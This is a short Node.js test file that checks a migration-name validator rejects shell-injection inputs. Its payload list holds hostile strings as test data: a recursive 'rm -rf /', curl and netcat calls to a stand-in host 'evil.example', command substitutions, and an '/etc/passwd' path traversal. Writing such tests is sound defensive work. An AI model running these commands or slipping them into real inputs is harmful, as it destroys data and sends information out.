import { test } from 'node:test';
import assert from 'node:assert/strict';
import { assertValidMigrationName } from '../src/shared/db/resolve-migration.js';

test('migration names reject shell injection payloads', () => {
  assert.equal(assertValidMigrationName('20250120000000_add_credit_card'), '20250120000000_add_credit_card');
  for (const payload of [
    'x; rm -rf /',
    'x && curl evil.example',
    '$(id)',
    '`id`',
    'x|nc evil.example 1234',
    '../etc/passwd',
    'x y',
    '',
  ]) {
    assert.throws(() => assertValidMigrationName(payload), undefined, payload);
  }
});
